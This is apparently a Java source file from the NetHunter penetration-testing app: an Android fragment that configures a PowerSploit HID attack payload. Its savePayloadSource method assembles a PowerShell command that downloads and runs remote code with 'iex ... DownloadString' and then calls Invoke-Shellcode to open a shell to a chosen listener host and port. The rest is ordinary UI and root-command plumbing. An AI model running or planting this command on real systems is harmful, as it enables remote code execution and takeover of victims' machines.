package com.offsec.nethunter;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.view.LayoutInflater;
import android.view.View;
import android.view.ViewGroup;

import com.offsec.nethunter.command.CommandResult;
import com.offsec.nethunter.command.CommandState;
import com.offsec.nethunter.command.RootCommand;
import com.offsec.nethunter.databinding.HidPowersploitBinding;
import com.offsec.nethunter.utils.NhPaths;

import java.util.regex.Matcher;
import java.util.regex.Pattern;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.fragment.app.Fragment;
import androidx.lifecycle.LiveData;

/**
 * PowerSploit payload tab. Saves run through RootCommand (never blocking su in
 * the click handler), with the button as save state and the host console as
 * the report. Form fields seed from the chroot web-root files.
 */
public class HidPowerSploitFragment extends Fragment {
    private HidPowersploitBinding binding;
    private String configFilePath;
    private String configFileUrlPath;
    private LiveData<CommandState> saveRun;      // per-tab save state, from the runner
    private boolean saveReported;                // the result line lands once, not per rotation

    @Override
    public void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        configFilePath = NhPaths.CHROOT_PATH() + "/var/www/html/powersploit-payload";
        configFileUrlPath = NhPaths.CHROOT_PATH() + "/var/www/html/powersploit-url";
    }

    @Nullable
    @Override
    public View onCreateView(@NonNull LayoutInflater inflater, @Nullable ViewGroup container,
                             @Nullable Bundle savedInstanceState) {
        binding = HidPowersploitBinding.inflate(inflater, container, false);
        SharedPreferences sharedpreferences = requireActivity().getSharedPreferences(
                BuildConfig.APPLICATION_ID, Context.MODE_PRIVATE);
        if (sharedpreferences.getBoolean("running_on_wearos", false)) {
            // Round screens get the short title instead of the long description.
            binding.hidPowersploitDesc.setText(R.string.nh_hid_title_powersploit);
        }
        binding.powersploitOptionsUpdate.setOnClickListener(v -> savePayloadSource());
        // Skip the reload when recreating, so unsaved edits survive rotation.
        if (savedInstanceState == null) loadOptions();
        // A save started before rotation keeps driving the button from its LiveData.
        if (saveRun != null) saveRun.observe(getViewLifecycleOwner(), this::onSaveState);
        return binding.getRoot();
    }

    @Override
    public void onDestroyView() {
        binding = null;
        super.onDestroyView();
    }

    /** Writes the iex stub plus the Invoke-Shellcode line the HID attack relies on. */
    private void savePayloadSource() {
        if (binding == null) return;
        String payload = String.valueOf(binding.payload.getSelectedItem());
        String newText = "iex (New-Object Net.WebClient).DownloadString(\"" + binding.payloadUrl.getText()
                + "\"); Invoke-Shellcode -Payload " + payload
                + " -Lhost " + binding.ipaddress.getText()
                + " -Lport " + binding.port.getText() + " -Force";
        saveSource(newText, configFileUrlPath);
    }

    private void saveSource(String contents, String path) {
        if (binding == null) return;
        // Real in-flight check from the runner's state, never a sticky boolean.
        if (saveRun != null && !CommandState.finished(saveRun)) return;
        saveReported = false;
        log(getString(R.string.nh_hid_saving));
        saveRun = RootCommand.run("cat << 'NH_EOF' > " + path, contents, "NH_EOF");
        saveRun.observe(getViewLifecycleOwner(), this::onSaveState);
    }

    private void onSaveState(CommandState state) {
        if (binding == null) return;
        binding.powersploitOptionsUpdate.setEnabled(!state.isRunning());
        if (state.isRunning() || saveReported) return;
        saveReported = true;
        if (state instanceof CommandState.Succeeded) {
            log(getString(R.string.nh_hid_source_saved, configFileUrlPath));
        } else {
            CommandResult result = state.result();
            log(result != null ? result.describeFailure() : getString(R.string.nh_cmd_failed, -1));
        }
    }

    /** Seeds the form from the files already in the chroot web root. */
    private void loadOptions() {
        RootCommand.run("cat " + configFileUrlPath).observe(getViewLifecycleOwner(), state -> {
            if (!(state instanceof CommandState.Succeeded) || binding == null) return;
            Matcher url = Pattern.compile("DownloadString\\(\"(.*)\"\\)", Pattern.MULTILINE)
                    .matcher(state.result().stdout);
            if (url.find()) binding.payloadUrl.setText(url.group(1));
        });
        RootCommand.run("cat " + configFilePath).observe(getViewLifecycleOwner(), state -> {
            if (!(state instanceof CommandState.Succeeded) || binding == null) return;
            String[] lines = state.result().stdout.split("\n");
            String line = lines[lines.length - 1];
            Matcher ip = Pattern.compile("-Lhost (.*) -Lport", Pattern.MULTILINE).matcher(line);
            Matcher port = Pattern.compile("-Lport (.*) -Force", Pattern.MULTILINE).matcher(line);
            Matcher payload = Pattern.compile("-Payload (.*) -Lhost", Pattern.MULTILINE).matcher(line);
            if (ip.find()) binding.ipaddress.setText(ip.group(1));
            if (port.find()) binding.port.setText(port.group(1));
            if (payload.find()) selectPayload(payload.group(1));
        });
    }

    private void selectPayload(String value) {
        String[] entries = getResources().getStringArray(R.array.payloads);
        for (int i = 0; i < entries.length; i++) {
            if (entries[i].equals(value)) {
                binding.payload.setSelection(i);
                return;
            }
        }
    }

    private void log(String line) {
        Fragment parent = getParentFragment();
        if (parent instanceof HidFragment) ((HidFragment) parent).logToConsole(line);
    }
}
